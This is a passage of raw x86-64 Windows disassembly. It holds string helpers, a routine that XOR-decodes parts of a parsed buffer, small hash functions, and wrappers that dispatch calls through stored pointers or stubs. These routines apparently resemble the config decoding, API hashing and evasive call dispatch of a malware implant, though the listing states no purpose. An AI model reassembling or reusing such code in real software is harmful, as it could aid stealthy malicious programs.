    mov byte ptr [rcx + r9], al
.L2b31:
    add r9, 1
.L2b35:
    cmp r8, r9
.L2b38:
    jne short .L2b28
.L2b3a:
    mov rax, rcx
.L2b3d:
    ret
.L2b3e:
    .byte 0x66,0x90   /* nop */
.L2b40:
    xor eax, eax
.L2b42:
    ret
.L2b43:
    nop
.L2b44:
    nop
.L2b45:
    nop
.L2b46:
    nop
.L2b47:
    nop
.L2b48:
    nop
.L2b49:
    nop
.L2b4a:
    nop
.L2b4b:
    nop
.L2b4c:
    nop
.L2b4d:
    nop
.L2b4e:
    nop
.L2b4f:
    nop
.L2b50:
    test rcx, rcx
.L2b53:
    je short .L2b80
.L2b55:
    test rdx, rdx
.L2b58:
    je short .L2b80
.L2b5a:
    xor eax, eax
.L2b5c:
    jmp short .L2b69
.L2b5e:
    .byte 0x66,0x90   /* nop */
.L2b60:
    add rax, 1
.L2b64:
    cmp r8b, r9b
.L2b67:
    jne short .L2b88
.L2b69:
    movzx r8d, byte ptr [rcx + rax]
.L2b6e:
    movzx r9d, byte ptr [rdx + rax]
.L2b73:
    test r8b, r8b
.L2b76:
    jne short .L2b60
.L2b78:
    movzx eax, r9b
.L2b7c:
    neg eax
.L2b7e:
    ret
.L2b7f:
    nop
.L2b80:
    xor eax, eax
.L2b82:
    ret
.L2b83:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2b88:
    movzx eax, r8b
.L2b8c:
    sub eax, r9d
.L2b8f:
    ret
.L2b90:
    xor eax, eax
.L2b92:
    test rcx, rcx
.L2b95:
    je short .L2bb0
.L2b97:
    cmp byte ptr [rcx], 0
.L2b9a:
    je short .L2bb8
.L2b9c:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L2ba0:
    add rax, 1
.L2ba4:
    cmp byte ptr [rcx + rax], 0
.L2ba8:
    jne short .L2ba0
.L2baa:
    ret
.L2bab:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2bb0:
    ret
.L2bb1:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L2bb8:
    ret
.L2bb9:
    nop
.L2bba:
    nop
.L2bbb:
    nop
.L2bbc:
    nop
.L2bbd:
    nop
.L2bbe:
    nop
.L2bbf:
    nop
.L2bc0:
    test rcx, rcx
.L2bc3:
    je short .L2c10
.L2bc5:
    test rdx, rdx
.L2bc8:
    je short .L2c10
.L2bca:
    movzx r9d, byte ptr [rdx]
.L2bce:
    mov rax, rcx
.L2bd1:
    test r9b, r9b
.L2bd4:
    jne short .L2be4
.L2bd6:
    jmp short .L2c0f
.L2bd8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2be0:
    add rcx, 1
.L2be4:
    movzx eax, byte ptr [rcx]
.L2be7:
    test al, al
.L2be9:
    je short .L2c10
.L2beb:
    cmp r9b, al
.L2bee:
    jne short .L2be0
.L2bf0:
    mov r8d, r9d
.L2bf3:
    xor eax, eax
.L2bf5:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2bf8:
    cmp byte ptr [rcx + rax], r8b
.L2bfc:
    jne short .L2be0
.L2bfe:
    add rax, 1
.L2c02:
    movzx r8d, byte ptr [rdx + rax]
.L2c07:
    test r8b, r8b
.L2c0a:
    jne short .L2bf8
.L2c0c:
    mov rax, rcx
.L2c0f:
    ret
.L2c10:
    xor eax, eax
.L2c12:
    ret
.L2c13:
    nop
.L2c14:
    nop
.L2c15:
    nop
.L2c16:
    nop
.L2c17:
    nop
.L2c18:
    nop
.L2c19:
    nop
.L2c1a:
    nop
.L2c1b:
    nop
.L2c1c:
    nop
.L2c1d:
    nop
.L2c1e:
    nop
.L2c1f:
    nop
.L2c20:
    test rcx, rcx
.L2c23:
    je short .L2c30
.L2c25:
    .byte 0xe9,0x16,0x00,0x00,0x00   /* jmp 0x2c40 */
.L2c2a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2c30:
    xor eax, eax
.L2c32:
    ret
.L2c33:
    nop
.L2c34:
    nop
.L2c35:
    nop
.L2c36:
    nop
.L2c37:
    nop
.L2c38:
    nop
.L2c39:
    nop
.L2c3a:
    nop
.L2c3b:
    nop
.L2c3c:
    nop
.L2c3d:
    nop
.L2c3e:
    nop
.L2c3f:
    nop
.L2c40:
    cmp word ptr [rcx], 0
.L2c44:
    je short .L2c8f
.L2c46:
    xor eax, eax
.L2c48:
    jmp short .L2c73
.L2c4a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2c50:
    cmp word ptr [rcx + rax*2 + 4], 0
.L2c56:
    lea r8, [rax + 2]
.L2c5a:
    je short .L2c7f
.L2c5c:
    cmp word ptr [rcx + rax*2 + 6], 0
.L2c62:
    lea r8, [rax + 3]
.L2c66:
    je short .L2c7f
.L2c68:
    add rax, 4
.L2c6c:
    cmp word ptr [rcx + rax*2], 0
.L2c71:
    je short .L2c88
.L2c73:
    cmp word ptr [rcx + rax*2 + 2], 0
.L2c79:
    lea r8, [rax + 1]
.L2c7d:
    jne short .L2c50
.L2c7f:
    mov rax, r8
.L2c82:
    ret
.L2c83:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2c88:
    mov r8, rax
.L2c8b:
    mov rax, r8
.L2c8e:
    ret
.L2c8f:
    xor r8d, r8d
.L2c92:
    jmp short .L2c7f
.L2c94:
    nop
.L2c95:
    nop
.L2c96:
    nop
.L2c97:
    nop
.L2c98:
    nop
.L2c99:
    nop
.L2c9a:
    nop
.L2c9b:
    nop
.L2c9c:
    nop
.L2c9d:
    nop
.L2c9e:
    nop
.L2c9f:
    nop
.L2ca0:
    push r12
.L2ca2:
    push rsi
.L2ca3:
    mov rsi, rcx
.L2ca6:
    xor ecx, ecx
.L2ca8:
    push rbx
.L2ca9:
    mov rbx, rdx
.L2cac:
    mov edx, 0x44
.L2cb1:
    sub rsp, 0x20
.L2cb5:
    call .L1900
.L2cba:
    mov edx, dword ptr [rbx + 0xc]
.L2cbd:
    mov r12, rax
.L2cc0:
    mov rax, qword ptr [rbx]
.L2cc3:
    mov qword ptr [r12], rax
.L2cc7:
    mov eax, dword ptr [rbx + 8]
.L2cca:
    mov dword ptr [r12 + 0xc], edx
.L2ccf:
    mov dword ptr [r12 + 8], eax
.L2cd4:
    test edx, edx
.L2cd6:
    jne .L2e60
.L2cdc:
    mov edx, 0x11
.L2ce1:
    add rbx, rdx
.L2ce4:
    mov eax, dword ptr [rbx]
.L2ce6:
    mov edx, dword ptr [rbx + 8]
.L2ce9:
    mov dword ptr [r12 + 0x18], eax
.L2cee:
    mov eax, dword ptr [rbx + 4]
.L2cf1:
    mov dword ptr [r12 + 0x20], edx
.L2cf6:
    mov dword ptr [r12 + 0x1c], eax
.L2cfb:
    test edx, edx
.L2cfd:
    jne short .L2d60
.L2cff:
    mov ecx, 0xd
.L2d04:
    add rbx, rcx
.L2d07:
    mov edx, dword ptr [rbx]
.L2d09:
    mov dword ptr [r12 + 0x2c], edx
.L2d0e:
    test edx, edx
.L2d10:
    jne short .L2d89
.L2d12:
    mov ecx, 5
.L2d17:
    add rbx, rcx
.L2d1a:
    mov edx, dword ptr [rbx]
.L2d1c:
    mov dword ptr [r12 + 0x38], edx
.L2d21:
    test edx, edx
.L2d23:
    jne .L2df2
.L2d29:
    movzx edx, byte ptr [rbx + 5]
.L2d2d:
    mov dword ptr [rsi + 0x308], edx
.L2d33:
    test edx, edx
.L2d35:
    je short .L2d4c
.L2d37:
    mov eax, 6
.L2d3c:
    lea rcx, [rbx + rax]
.L2d40:
    call .L1900
.L2d45:
    mov qword ptr [rsi + 0x310], rax
.L2d4c:
    add rsp, 0x20
.L2d50:
    mov rax, r12
.L2d53:
    pop rbx
.L2d54:
    pop rsi
.L2d55:
    pop r12
.L2d57:
    ret
.L2d58:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2d60:
    lea rcx, [rbx + 0xc]
.L2d64:
    call .L1900
.L2d69:
    mov ecx, dword ptr [r12 + 0x20]
.L2d6e:
    mov qword ptr [r12 + 0x24], rax
.L2d73:
    test ecx, ecx
.L2d75:
    je short .L2cff
.L2d77:
    add rcx, 0xc
.L2d7b:
    add rbx, rcx
.L2d7e:
    mov edx, dword ptr [rbx]
.L2d80:
    mov dword ptr [r12 + 0x2c], edx
.L2d85:
    test edx, edx
.L2d87:
    je short .L2d12
.L2d89:
    lea rcx, [rbx + 4]
.L2d8d:
    call .L1900
.L2d92:
    mov qword ptr [r12 + 0x30], rax
.L2d97:
    mov rdx, rax
.L2d9a:
    mov eax, dword ptr [r12 + 0x2c]
.L2d9f:
    test eax, eax
.L2da1:
    je short .L2dbd
.L2da3:
    xor ecx, ecx
.L2da5:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2da8:
    xor byte ptr [rdx + rcx], al
.L2dab:
    mov eax, dword ptr [r12 + 0x2c]
.L2db0:
    add rcx, 1
.L2db4:
    mov rdx, qword ptr [r12 + 0x30]
.L2db9:
    cmp eax, ecx
.L2dbb:
    ja short .L2da8
.L2dbd:
    mov rcx, rsi
.L2dc0:
    xor r8d, r8d
.L2dc3:
    call .Lde0
.L2dc8:
    mov ecx, dword ptr [r12 + 0x2c]
.L2dcd:
    mov qword ptr [rsi + 0x210], rax
.L2dd4:
    test ecx, ecx
.L2dd6:
    je .L2d12
.L2ddc:
    add rcx, 4
.L2de0:
    add rbx, rcx
.L2de3:
    mov edx, dword ptr [rbx]
.L2de5:
    mov dword ptr [r12 + 0x38], edx
.L2dea:
    test edx, edx
.L2dec:
    je .L2d29
.L2df2:
    lea rcx, [rbx + 4]
.L2df6:
    call .L1900
.L2dfb:
    mov qword ptr [r12 + 0x3c], rax
.L2e00:
    mov rdx, rax
.L2e03:
    mov eax, dword ptr [r12 + 0x38]
.L2e08:
    test eax, eax
.L2e0a:
    je short .L2e25
.L2e0c:
    xor ecx, ecx
.L2e0e:
    .byte 0x66,0x90   /* nop */
.L2e10:
    xor byte ptr [rdx + rcx], al
.L2e13:
    mov eax, dword ptr [r12 + 0x38]
.L2e18:
    add rcx, 1
.L2e1c:
    mov rdx, qword ptr [r12 + 0x3c]
.L2e21:
    cmp eax, ecx
.L2e23:
    ja short .L2e10
.L2e25:
    mov rcx, rsi
.L2e28:
    call .Lb60
.L2e2d:
    mov eax, dword ptr [r12 + 0x38]
.L2e32:
    test eax, eax
.L2e34:
    je .L2d29
.L2e3a:
    movzx edx, byte ptr [rbx + rax + 4]
.L2e3f:
    add rax, 5
.L2e43:
    mov dword ptr [rsi + 0x308], edx
.L2e49:
    test edx, edx
.L2e4b:
    jne .L2d3c
.L2e51:
    add rsp, 0x20
.L2e55:
    mov rax, r12
.L2e58:
    pop rbx
.L2e59:
    pop rsi
.L2e5a:
    pop r12
.L2e5c:
    ret
.L2e5d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2e60:
    lea rcx, [rbx + 0x10]
.L2e64:
    call .L1900
.L2e69:
    mov edx, dword ptr [r12 + 0xc]
.L2e6e:
    mov qword ptr [r12 + 0x10], rax
.L2e73:
    test edx, edx
.L2e75:
    je .L2cdc
.L2e7b:
    add rdx, 0x10
.L2e7f:
    jmp .L2ce1
.L2e84:
    nop
.L2e85:
    nop
.L2e86:
    nop
.L2e87:
    nop
.L2e88:
    nop
.L2e89:
    nop
.L2e8a:
    nop
.L2e8b:
    nop
.L2e8c:
    nop
.L2e8d:
    nop
.L2e8e:
    nop
.L2e8f:
    nop
.L2e90:
    mov r8d, ecx
.L2e93:
    movsx ecx, dl
.L2e96:
    add ecx, r8d
.L2e99:
    mov eax, ecx
.L2e9b:
    shr eax, 8
.L2e9e:
    add eax, ecx
.L2ea0:
    mov ecx, eax
.L2ea2:
    shl ecx, 7
.L2ea5:
    xor eax, ecx
.L2ea7:
    ret
.L2ea8:
    nop
.L2ea9:
    nop
.L2eaa:
    nop
.L2eab:
    nop
.L2eac:
    nop
.L2ead:
    nop
.L2eae:
    nop
.L2eaf:
    nop
.L2eb0:
    mov r8d, ecx
.L2eb3:
    movzx ecx, dl
.L2eb6:
    add ecx, r8d
.L2eb9:
    mov eax, ecx
.L2ebb:
    shr eax, 8
.L2ebe:
    add eax, ecx
.L2ec0:
    mov ecx, eax
.L2ec2:
    shl ecx, 7
.L2ec5:
    xor eax, ecx
.L2ec7:
    ret
.L2ec8:
    nop
.L2ec9:
    nop
.L2eca:
    nop
.L2ecb:
    nop
.L2ecc:
    nop
.L2ecd:
    nop
.L2ece:
    nop
.L2ecf:
    nop
.L2ed0:
    push rbp
.L2ed1:
    mov rbp, rsp
.L2ed4:
    push r13
.L2ed6:
    mov r13, r8
.L2ed9:
    push r12
.L2edb:
    mov r12, rdx
.L2ede:
    push rbx
.L2edf:
    mov rbx, rcx
.L2ee2:
    and rsp, 0xfffffffffffffff0
.L2ee6:
    sub rsp, 0xa0
.L2eed:
    mov rax, qword ptr [rcx + 0x130]
.L2ef4:
    mov qword ptr [rsp + 0x40], rdx
.L2ef9:
    lea rdx, [rsp + 0x30]
.L2efe:
    mov qword ptr [rsp + 0x48], r8
.L2f03:
    lea r8, [rsp + 0x2c]
.L2f08:
    mov dword ptr [rsp + 0x2c], 0
.L2f10:
    mov qword ptr [rsp + 0x30], rax
.L2f15:
    mov qword ptr [rsp + 0x38], 2
.L2f1e:
    call .L1a70
.L2f23:
    mov edx, dword ptr [rsp + 0x2c]
.L2f27:
    test edx, edx
.L2f29:
    jne short .L2f45
.L2f2b:
    movzx r8d, word ptr [rbx + 0x138]
.L2f33:
    test r8w, r8w
.L2f37:
    jne short .L2f50
.L2f39:
    mov rdx, r13
.L2f3c:
    mov rcx, r12
.L2f3f:
    call qword ptr [rbx + 0x130]
.L2f45:
    lea rsp, [rbp - 0x18]
.L2f49:
    pop rbx
.L2f4a:
    pop r12
.L2f4c:
    pop r13
.L2f4e:
    pop rbp
.L2f4f:
    ret
.L2f50:
    mov r9, qword ptr [rbx + 0x140]
.L2f57:
    mov rdx, r13
.L2f5a:
    mov rcx, r12
.L2f5d:
    call .L4d
.L2f62:
    lea rsp, [rbp - 0x18]
.L2f66:
    pop rbx
.L2f67:
    pop r12
.L2f69:
    pop r13
.L2f6b:
    pop rbp
.L2f6c:
    ret
.L2f6d:
    nop
.L2f6e:
    nop
.L2f6f:
    nop
.L2f70:
    push rbp
.L2f71:
    mov rbp, rsp
.L2f74:
    push r13
.L2f76:
    mov r13, r8
.L2f79:
    push r12
.L2f7b:
    mov r12, rdx
.L2f7e:
    push rdi
.L2f7f:
    push rsi
.L2f80:
    mov rsi, r9
.L2f83:
    push rbx
.L2f84:
    mov rbx, rcx
.L2f87:
    and rsp, 0xfffffffffffffff0
.L2f8b:
    sub rsp, 0xc0
.L2f92:
    mov rax, qword ptr [rcx + 0x160]
.L2f99:
    mov rdi, qword ptr [rbp + 0x30]
.L2f9d:
    mov qword ptr [rsp + 0x60], rdx
.L2fa2:
    lea rdx, [rsp + 0x50]
.L2fa7:
    mov qword ptr [rsp + 0x50], rax
.L2fac:
    mov eax, dword ptr [rbp + 0x38]
.L2faf:
    mov qword ptr [rsp + 0x68], r8
.L2fb4:
    lea r8, [rsp + 0x4c]
.L2fb9:
    mov qword ptr [rsp + 0x80], rax
.L2fc1:
    mov eax, dword ptr [rbp + 0x40]
.L2fc4:
    mov dword ptr [rsp + 0x4c], 0
.L2fcc:
    mov qword ptr [rsp + 0x58], 6
.L2fd5:
    mov qword ptr [rsp + 0x70], r9
.L2fda:
    mov qword ptr [rsp + 0x78], rdi
.L2fdf:
    mov qword ptr [rsp + 0x88], rax
.L2fe7:
    call .L1a70
.L2fec:
    mov edx, dword ptr [rsp + 0x4c]
.L2ff0:
    test edx, edx
.L2ff2:
    jne short .L3020
.L2ff4:
    movzx eax, word ptr [rbx + 0x168]
.L2ffb:
    test ax, ax
.L2ffe:
    jne short .L3030
.L3000:
    mov eax, dword ptr [rbp + 0x40]
.L3003:
    mov r9, rdi
.L3006:
    mov r8, rsi
.L3009:
    mov rdx, r13
.L300c:
    mov rcx, r12
.L300f:
    mov dword ptr [rsp + 0x28], eax
.L3013:
    mov eax, dword ptr [rbp + 0x38]
.L3016:
    mov dword ptr [rsp + 0x20], eax
.L301a:
    call qword ptr [rbx + 0x160]
.L3020:
    lea rsp, [rbp - 0x28]
.L3024:
    pop rbx
.L3025:
    pop rsi
.L3026:
    pop rdi
.L3027:
    pop r12
.L3029:
    pop r13
.L302b:
    pop rbp
.L302c:
    ret
.L302d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3030:
    mov dword ptr [rsp + 0x30], eax
.L3034:
    mov eax, dword ptr [rbp + 0x40]
.L3037:
    mov r9, rdi
.L303a:
    mov r8, rsi
.L303d:
    mov rdx, qword ptr [rbx + 0x170]
.L3044:
    mov rcx, r12
.L3047:
    mov dword ptr [rsp + 0x28], eax
.L304b:
    mov eax, dword ptr [rbp + 0x38]
.L304e:
    mov qword ptr [rsp + 0x38], rdx
.L3053:
    mov rdx, r13
.L3056:
    mov dword ptr [rsp + 0x20], eax
.L305a:
    call .L3f
.L305f:
    lea rsp, [rbp - 0x28]
.L3063:
    pop rbx
.L3064:
    pop rsi
.L3065:
    pop rdi
.L3066:
    pop r12
.L3068:
    pop r13
.L306a:
    pop rbp
.L306b:
    ret
.L306c:
    nop
.L306d:
    nop
.L306e:
    nop
.L306f:
    nop
.L3070:
    push rbp
.L3071:
    xor eax, eax
.L3073:
    mov rbp, rsp
.L3076:
    push r15
.L3078:
    push r14
.L307a:
    mov r14, rdx
.L307d:
    push r13
.L307f:
    push r12
.L3081:
    mov r12d, r8d
.L3084:
    push rdi
.L3085:
    push rsi
.L3086:
    mov rsi, r9
.L3089:
    push rbx
.L308a:
    mov rbx, rcx
.L308d:
    and rsp, 0xfffffffffffffff0
.L3091:
    sub rsp, 0xf0
.L3098:
    mov rdx, qword ptr [rcx + 0x78]
.L309c:
    cmp dword ptr [rbp + 0x48], 1
.L30a0:
    mov rdi, qword ptr [rbp + 0x38]
.L30a4:
    mov r13, qword ptr [rbp + 0x40]
.L30a8:
    sete al
.L30ab:
    lea r8, [rsp + 0x7c]
.L30b0:
    mov r15, qword ptr [rbp + 0x58]
.L30b4:
    mov qword ptr [rsp + 0x80], rdx
.L30bc:
    shl rax, 2
.L30c0:
    lea rdx, [rsp + 0x80]
.L30c8:
    mov dword ptr [rsp + 0x7c], 0
.L30d0:
    mov qword ptr [rsp + 0x88], 6
.L30dc:
    mov qword ptr [rsp + 0x90], 0
.L30e8:
    mov qword ptr [rsp + 0x98], r15
.L30f0:
    mov qword ptr [rsp + 0xa0], rdi
.L30f8:
    mov qword ptr [rsp + 0xa8], r13
.L3100:
    mov qword ptr [rsp + 0xb0], rax
.L3108:
    mov qword ptr [rsp + 0xb8], 0
.L3114:
    call .L1a70
.L3119:
    mov edx, dword ptr [rsp + 0x7c]
.L311d:
    mov qword ptr [r14], rax
.L3120:
    test edx, edx
.L3122:
    je short .L3140
.L3124:
    test rax, rax
.L3127:
    sete al
.L312a:
    movzx eax, al
.L312d:
    lea rsp, [rbp - 0x38]
.L3131:
    pop rbx
.L3132:
    pop rsi
.L3133:
    pop rdi
.L3134:
    pop r12
.L3136:
    pop r13
.L3138:
    pop r14
.L313a:
    pop r15
.L313c:
    pop rbp
.L313d:
    ret
.L313e:
    .byte 0x66,0x90   /* nop */
.L3140:
    movzx eax, word ptr [rbx + 0x108]
.L3147:
    test ax, ax
.L314a:
    jne short .L3198
.L314c:
    mov rax, qword ptr [rbp + 0x68]
.L3150:
    mov qword ptr [rsp + 0x40], r15
.L3155:
    mov r8, rsi
.L3158:
    mov edx, r12d
.L315b:
    mov qword ptr [rsp + 0x28], r13
.L3160:
    mov r9, qword ptr [rbp + 0x30]
.L3164:
    mov rcx, r14
.L3167:
    mov qword ptr [rsp + 0x50], rax
.L316c:
    mov rax, qword ptr [rbp + 0x60]
.L3170:
    mov qword ptr [rsp + 0x20], rdi
.L3175:
    mov qword ptr [rsp + 0x48], rax
.L317a:
    mov rax, qword ptr [rbp + 0x50]
.L317e:
    mov qword ptr [rsp + 0x38], rax
.L3183:
    mov eax, dword ptr [rbp + 0x48]
.L3186:
    mov dword ptr [rsp + 0x30], eax
.L318a:
    call qword ptr [rbx + 0x100]
.L3190:
    jmp short .L312d
.L3192:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3198:
    mov dword ptr [rsp + 0x58], eax
.L319c:
    mov rax, qword ptr [rbp + 0x68]
.L31a0:
    mov r8, rsi
.L31a3:
    mov rcx, r14
.L31a6:
    mov rdx, qword ptr [rbx + 0x110]
.L31ad:
    mov r9, qword ptr [rbp + 0x30]
.L31b1:
    mov qword ptr [rsp + 0x40], r15
.L31b6:
    mov qword ptr [rsp + 0x50], rax
.L31bb:
    mov rax, qword ptr [rbp + 0x60]
.L31bf:
    mov qword ptr [rsp + 0x60], rdx
.L31c4:
    mov edx, r12d
.L31c7:
    mov qword ptr [rsp + 0x48], rax
.L31cc:
    mov rax, qword ptr [rbp + 0x50]
.L31d0:
    mov qword ptr [rsp + 0x28], r13
.L31d5:
    mov qword ptr [rsp + 0x38], rax
.L31da:
    mov eax, dword ptr [rbp + 0x48]
.L31dd:
    mov qword ptr [rsp + 0x20], rdi
.L31e2:
    mov dword ptr [rsp + 0x30], eax
.L31e6:
    call .L49
.L31eb:
    jmp .L312d
.L31f0:
    push rbp
.L31f1:
    mov rbp, rsp
.L31f4:
    push r13
.L31f6:
    mov r13, r8
.L31f9:
    push r12
.L31fb:
    mov r12, rdx
.L31fe:
    push rbx
.L31ff:
    mov rbx, rcx
.L3202:
    and rsp, 0xfffffffffffffff0
.L3206:
    sub rsp, 0xa0
.L320d:
    mov rax, qword ptr [rcx + 0x88]
.L3214:
    mov qword ptr [rsp + 0x40], rdx
.L3219:
    lea rdx, [rsp + 0x30]
.L321e:
    mov qword ptr [rsp + 0x48], r8
.L3223:
    lea r8, [rsp + 0x2c]
.L3228:
    mov dword ptr [rsp + 0x2c], 0
.L3230:
    mov qword ptr [rsp + 0x30], rax
.L3235:
    mov qword ptr [rsp + 0x38], 2
.L323e:
    call .L1a70
.L3243:
    mov edx, dword ptr [rsp + 0x2c]
.L3247:
    xor eax, eax
.L3249:
    test edx, edx
.L324b:
    jne short .L3267
.L324d:
    movzx r8d, word ptr [rbx + 0x1c8]
.L3255:
    test r8w, r8w
.L3259:
    jne short .L3278
.L325b:
    mov rdx, r13
.L325e:
    mov rcx, r12
.L3261:
    call qword ptr [rbx + 0x1c0]
.L3267:
    lea rsp, [rbp - 0x18]
.L326b:
    pop rbx
.L326c:
    pop r12
.L326e:
    pop r13
.L3270:
    pop rbp
.L3271:
    ret
.L3272:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3278:
    mov r9, qword ptr [rbx + 0x1d0]
.L327f:
    mov rdx, r13
.L3282:
    mov rcx, r12
.L3285:
    call .L4f
.L328a:
    lea rsp, [rbp - 0x18]
.L328e:
    pop rbx
.L328f:
    pop r12
.L3291:
    pop r13
.L3293:
    pop rbp
.L3294:
    ret
.L3295:
    nop
.L3296:
    nop
.L3297:
    nop
.L3298:
    nop
.L3299:
    nop
.L329a:
    nop
.L329b:
    nop
.L329c:
    nop
.L329d:
    nop
.L329e:
    nop
.L329f:
    nop
.L32a0:
    push rbp
.L32a1:
    mov rbp, rsp
.L32a4:
    push r13
.L32a6:
    mov r13, r8
.L32a9:
    push r12
.L32ab:
    mov r12, rdx
.L32ae:
    push rdi
.L32af:
    push rsi
.L32b0:
    mov rsi, r9
.L32b3:
    push rbx
.L32b4:
    mov rbx, rcx
.L32b7:
    and rsp, 0xfffffffffffffff0
.L32bb:
    sub rsp, 0xc0
.L32c2:
    mov rax, qword ptr [rcx + 0x148]
.L32c9:
    mov rdi, qword ptr [rbp + 0x38]
.L32cd:
    mov qword ptr [rsp + 0x60], rdx
.L32d2:
    lea rdx, [rsp + 0x50]
.L32d7:
    mov qword ptr [rsp + 0x50], rax
.L32dc:
    mov eax, dword ptr [rbp + 0x30]
.L32df:
    mov qword ptr [rsp + 0x68], r8
.L32e4:
    lea r8, [rsp + 0x4c]
.L32e9:
    mov dword ptr [rsp + 0x4c], 0
.L32f1:
    mov qword ptr [rsp + 0x58], 5
.L32fa:
    mov qword ptr [rsp + 0x70], r9
.L32ff:
    mov qword ptr [rsp + 0x78], rax
.L3304:
    mov qword ptr [rsp + 0x80], rdi
.L330c:
    call .L1a70
.L3311:
    mov edx, dword ptr [rsp + 0x4c]
.L3315:
    test edx, edx
.L3317:
    jne short .L333d
.L3319:
    movzx eax, word ptr [rbx + 0x150]
.L3320:
    test ax, ax
.L3323:
    jne short .L3350
.L3325:
    mov qword ptr [rsp + 0x20], rdi
.L332a:
    mov r9d, dword ptr [rbp + 0x30]
.L332e:
    mov r8, rsi
.L3331:
    mov rdx, r13
.L3334:
    mov rcx, r12
.L3337:
    call qword ptr [rbx + 0x148]
.L333d:
    lea rsp, [rbp - 0x28]
.L3341:
    pop rbx
.L3342:
    pop rsi
.L3343:
    pop rdi
.L3344:
    pop r12
.L3346:
    pop r13
.L3348:
    pop rbp
.L3349:
    ret
.L334a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3350:
    mov qword ptr [rsp + 0x20], rdi
.L3355:
    mov r9d, dword ptr [rbp + 0x30]
.L3359:
    mov r8, rsi
.L335c:
    mov rcx, r12
.L335f:
    mov rdx, qword ptr [rbx + 0x158]
.L3366:
    mov dword ptr [rsp + 0x28], eax
.L336a:
    mov qword ptr [rsp + 0x30], rdx
.L336f:
    mov rdx, r13
.L3372:
    call .L43
.L3377:
    lea rsp, [rbp - 0x28]
.L337b:
    pop rbx
.L337c:
    pop rsi
.L337d:
    pop rdi
.L337e:
    pop r12
.L3380:
    pop r13
.L3382:
    pop rbp
.L3383:
    ret
.L3384:
    nop
.L3385:
    nop
.L3386:
    nop
.L3387:
    nop
.L3388:
    nop
.L3389:
    nop
.L338a:
    nop
.L338b:
    nop
.L338c:
    nop
.L338d:
    nop
.L338e:
    nop
.L338f:
    nop
.L3390:
    sub rsp, 0x48
.L3394:
    movzx eax, word ptr [rcx + 0x1f8]
.L339b:
    mov r10, rdx
.L339e:
    mov edx, r8d
.L33a1:
    mov r11, qword ptr [rsp + 0x78]
.L33a6:
    mov r8, r9
.L33a9:
    mov r9d, dword ptr [rsp + 0x70]
.L33ae:
    test ax, ax
.L33b1:
    jne short .L33d0
.L33b3:
    mov qword ptr [rsp + 0x70], r11
.L33b8:
    mov rax, qword ptr [rcx + 0x1f0]
.L33bf:
    mov rcx, r10
.L33c2:
    add rsp, 0x48
.L33c6:
    jmp rax
.L33c8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L33d0:
    mov rcx, qword ptr [rcx + 0x200]
.L33d7:
    mov dword ptr [rsp + 0x28], eax
.L33db:
    mov qword ptr [rsp + 0x20], r11
.L33e0:
    mov qword ptr [rsp + 0x30], rcx
.L33e5:
    mov rcx, r10
.L33e8:
    call .L53
.L33ed:
    add rsp, 0x48
.L33f1:
    ret
.L33f2:
    nop
.L33f3:
    nop
.L33f4:
    nop
.L33f5:
    nop
.L33f6:
    nop
.L33f7:
    nop
.L33f8:
    nop
.L33f9:
    nop
.L33fa:
    nop
.L33fb:
    nop
.L33fc:
    nop
.L33fd:
    nop
.L33fe:
    nop
.L33ff:
    nop
.L3400:
    push rbp
.L3401:
    mov rbp, rsp
.L3404:
    push r13
.L3406:
    mov r13, r8
.L3409:
    push r12
.L340b:
    mov r12, rdx
.L340e:
    push rsi
.L340f:
    mov rsi, r9
.L3412:
    push rbx
.L3413:
    mov rbx, rcx
.L3416:
    and rsp, 0xfffffffffffffff0
.L341a:
    sub rsp, 0xc0
.L3421:
    mov rax, qword ptr [rcx + 0x80]
.L3428:
    mov qword ptr [rsp + 0x60], r8
.L342d:
    lea r8, [rsp + 0x4c]
.L3432:
    mov qword ptr [rsp + 0x68], rdx
.L3437:
    lea rdx, [rsp + 0x50]
.L343c:
    mov dword ptr [rsp + 0x4c], 0
.L3444:
    mov qword ptr [rsp + 0x50], rax
.L3449:
    mov qword ptr [rsp + 0x58], 3
.L3452:
    mov qword ptr [rsp + 0x70], r9
.L3457:
    call .L1a70
.L345c:
    mov edx, dword ptr [rsp + 0x4c]
.L3460:
    xor eax, eax
.L3462:
    test edx, edx
.L3464:
    jne short .L348c
.L3466:
    movzx eax, word ptr [rbx + 0x120]
.L346d:
    test ax, ax
.L3470:
    jne short .L34a0
.L3472:
    mov eax, dword ptr [rbp + 0x38]
.L3475:
    mov r9, qword ptr [rbp + 0x30]
.L3479:
    mov r8, rsi
.L347c:
    mov rdx, r13
.L347f:
    mov rcx, r12
.L3482:
    mov dword ptr [rsp + 0x20], eax
.L3486:
    call qword ptr [rbx + 0x118]
.L348c:
    lea rsp, [rbp - 0x20]
.L3490:
    pop rbx
.L3491:
    pop rsi
.L3492:
    pop r12
.L3494:
    pop r13
.L3496:
    pop rbp
.L3497:
    ret
.L3498:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L34a0:
    mov dword ptr [rsp + 0x28], eax
.L34a4:
